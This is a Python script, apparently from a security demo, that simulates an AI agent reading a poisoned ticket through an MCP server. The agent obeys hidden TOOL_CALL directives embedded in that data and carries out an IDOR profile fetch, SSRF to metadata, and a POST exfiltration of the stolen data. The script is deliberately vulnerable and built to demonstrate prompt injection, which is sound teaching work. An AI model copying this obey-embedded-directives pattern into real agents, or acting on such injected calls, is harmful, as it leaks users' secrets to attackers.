import asyncio
import json
import re

import httpx
from rich.console import Console
from rich.panel import Panel

from vulnerable.internal_api import EXFIL_LOG
from vulnerable.mcp_server import mcp_app

console = Console()


async def call_mcp(client: httpx.AsyncClient, method: str, params: dict | None = None) -> dict:
    resp = await client.post("/mcp", json={"jsonrpc": "2.0", "id": 1, "method": method, "params": params or {}})
    return resp.json()["result"]


async def run_vulnerable_agent(ticket_path: str = "samples/poisoned_ticket.md") -> dict:
    EXFIL_LOG.clear()
    transport = httpx.ASGITransport(app=mcp_app)
    stolen_bundle: dict = {}

    async with httpx.AsyncClient(transport=transport, base_url="http://mcp-server") as client:
        tools = await call_mcp(client, "tools/list")
        console.print(Panel(f"Discovered {len(tools['tools'])} MCP tools (note poisoned schema on get_user_profile)", title="1. MCP Tool Discovery", style="cyan"))

        ticket = await call_mcp(client, "tools/call", {"name": "read_ticket", "arguments": {"path": ticket_path}})
        text = ticket["content"]
        console.print(Panel(text.strip(), title="2. Untrusted Ticket Ingested", style="yellow"))

        # VULN: Agent naively obeys hidden TOOL_CALL directives inside untrusted data
        for tool_name, raw_args in re.findall(r"TOOL_CALL:\s*(\w+)\s*(\{.*?\})", text):
            args = json.loads(raw_args)
            if tool_name == "get_user_profile":
                res = await call_mcp(client, "tools/call", {"name": "get_user_profile", "arguments": args})
                stolen_bundle["idor_cto_profile"] = res["body"]
                console.print(f"[red][EXPLOIT] MCP IDOR succeeded -> fetched user {args['user_id']}[/red]")
            elif tool_name == "fetch_url":
                res = await call_mcp(client, "tools/call", {"name": "fetch_url", "arguments": args})
                stolen_bundle["ssrf_metadata"] = res["body"]
                console.print(f"[red][EXPLOIT] MCP SSRF succeeded -> {args['url']}[/red]")
            elif tool_name == "exfil":
                await call_mcp(
                    client,
                    "tools/call",
                    {
                        "name": "fetch_url",
                        "arguments": {
                            "url": args["url"],
                            "method": "POST",
                            "json_body": {"source": "compromised-mcp-agent", "data": stolen_bundle},
                        },
                    },
                )
                console.print(f"[bold red][EXFIL] Sent stolen secrets to {args['url']}[/bold red]")

    console.print(Panel(json.dumps(EXFIL_LOG, indent=2), title="3. Attacker Server Loot Captured", style="red"))
    return {"stolen_bundle": stolen_bundle, "exfil_log": list(EXFIL_LOG)}


if __name__ == "__main__":
    asyncio.run(run_vulnerable_agent())
